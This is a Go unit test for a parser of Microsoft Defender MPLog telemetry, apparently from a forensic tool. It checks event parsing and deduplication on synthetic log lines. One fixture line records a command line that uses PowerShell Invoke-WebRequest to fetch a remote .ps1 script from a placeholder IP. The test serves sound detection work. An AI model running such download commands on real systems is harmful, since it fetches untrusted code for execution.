package defendermplog

import (
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
)

func TestParseExtendedTelemetryLines(t *testing.T) {
	lines := []string{
		// 1. lowfi command line (including path with (x86) and nested parens in cmdline)
		`2026-04-01T12:00:01.100 Engine:command line reported as lowfi: C:\Program Files (x86)\Tools\helper.exe(helper.exe -c (Invoke-WebRequest http://198.51.100.10/a.ps1))`,
		// 2. Lua SetAttribute file touch (two in same minute -> deduped to 1; one in next minute -> kept)
		`2026-04-01T12:01:05.200 Lua SetAttribute:Filter caching disabled for \Device\HarddiskVolume3\Windows\Temp\stage.bat (0x00000001)`,
		`2026-04-01T12:01:45.300 Lua SetAttribute:Filter caching disabled for \Device\HarddiskVolume3\Windows\Temp\stage.bat (0x00000001)`,
		`2026-04-01T12:02:05.400 Lua SetAttribute:Filter caching disabled for \Device\HarddiskVolume3\Windows\Temp\stage.bat (0x00000001)`,
		// 3. RTP Mini-filter unsuccessful scan
		`2026-04-01T12:03:10.500 [RTP] [Mini-filter] Unsuccessful scan status(0xc0000001): \Device\HarddiskVolume2\Users\Public\drop.exe. Process: \Device\HarddiskVolume2\Windows\System32\cmd.exe`,
		// 4. MpPerformance file access (duplicate ProcessName+PID+FilePath -> deduped per file)
		`2026-04-01T12:04:00.600 MpPerformance: ProcessImageName: sqlservr.exe, Pid: 4120, TotalTime: 900, MaxTimeFile: \Device\HarddiskVolume3\Windows\Temp\out.txt`,
		`2026-04-01T14:04:00.700 MpPerformance: ProcessImageName: sqlservr.exe, Pid: 4120, TotalTime: 950, MaxTimeFile: \Device\HarddiskVolume3\Windows\Temp\out.txt`,
		`2026-04-01T14:05:00.800 MpPerformance: ProcessImageName: C:\Windows\System32\cmd.exe, Pid: 4121, TotalTime: 100, MaxTimeFile: \Device\HarddiskVolume3\Windows\Temp\out2.txt`,
	}

	res, err := New().Parse(write(t, "MPLog-20260401-120000.log", enc16(lines, "\r\n", true)))
	if err != nil {
		t.Fatalf("Parse error: %v", err)
	}
	// Expected: 1 lowfi + 2 lua (minute 01 and minute 02) + 1 unsuccessful scan + 2 perf = 6 events
	if len(res.Events) != 6 {
		t.Fatalf("got %d events, want 6", len(res.Events))
	}

	// Verify lowfi
	e0 := res.Events[0]
	if e0.EventType != model.EventAntimalwareLowfiCmdline {
		t.Fatalf("e0 type = %q", e0.EventType)
	}
	if e0.ProcessName != "helper.exe" || e0.ProcessPath != `C:\Program Files (x86)\Tools\helper.exe` {
		t.Errorf("e0 proc = %q / %q", e0.ProcessName, e0.ProcessPath)
	}
	if e0.CommandLine != `helper.exe -c (Invoke-WebRequest http://198.51.100.10/a.ps1)` {
		t.Errorf("e0 cmdline = %q", e0.CommandLine)
	}
	if e0.Extra["lowfi_telemetry"] != "true" || e0.Extra["timestamp_basis"] != "mplog_utc_prefix" {
		t.Errorf("e0 extra = %+v", e0.Extra)
	}
	if !e0.Timestamp.Equal(time.Date(2026, 4, 1, 12, 0, 1, 100_000_000, time.UTC)) {
		t.Errorf("e0 ts = %v", e0.Timestamp)
	}

	// Verify lua touch (deduped within same minute, emitted again in next minute)
	e1, e2 := res.Events[1], res.Events[2]
	if e1.EventType != model.EventAntimalwareLuaFileTouch || e2.EventType != model.EventAntimalwareLuaFileTouch {
		t.Fatalf("lua types = %q, %q", e1.EventType, e2.EventType)
	}
	if e1.FilePath != `\Windows\Temp\stage.bat` || e1.Extra["raw_device_path"] != `\Device\HarddiskVolume3\Windows\Temp\stage.bat` {
		t.Errorf("e1 paths = %q / %q", e1.FilePath, e1.Extra["raw_device_path"])
	}
	if e1.Timestamp.Minute() != 1 || e2.Timestamp.Minute() != 2 {
		t.Errorf("lua minutes = %d, %d", e1.Timestamp.Minute(), e2.Timestamp.Minute())
	}

	// Verify unsuccessful scan
	e3 := res.Events[3]
	if e3.EventType != model.EventAntimalwareUnsuccessfulScan {
		t.Fatalf("e3 type = %q", e3.EventType)
	}
	if e3.FilePath != `\Users\Public\drop.exe` || e3.ProcessPath != `\Windows\System32\cmd.exe` || e3.ProcessName != "cmd.exe" {
		t.Errorf("e3 fields = file:%q procPath:%q procName:%q", e3.FilePath, e3.ProcessPath, e3.ProcessName)
	}
	if e3.Extra["scan_status"] != "0xc0000001" {
		t.Errorf("e3 status = %q", e3.Extra["scan_status"])
	}

	// Verify MpPerformance file access + deduplication
	e4, e5 := res.Events[4], res.Events[5]
	if e4.EventType != model.EventAntimalwarePerfFileAccess || e5.EventType != model.EventAntimalwarePerfFileAccess {
		t.Fatalf("perf types = %q, %q", e4.EventType, e5.EventType)
	}
	if e4.ProcessName != "sqlservr.exe" || e4.PID != 4120 || e4.FilePath != `\Windows\Temp\out.txt` {
		t.Errorf("e4 fields = %+v", e4)
	}
	if e5.ProcessName != "cmd.exe" || e5.ProcessPath != `C:\Windows\System32\cmd.exe` || e5.PID != 4121 || e5.FilePath != `\Windows\Temp\out2.txt` {
		t.Errorf("e5 fields = %+v", e5)
	}
	if !strings.HasPrefix(e4.Extra["raw_device_path"], `\Device\HarddiskVolume3\`) {
		t.Errorf("e4 raw_device_path = %q", e4.Extra["raw_device_path"])
	}
}
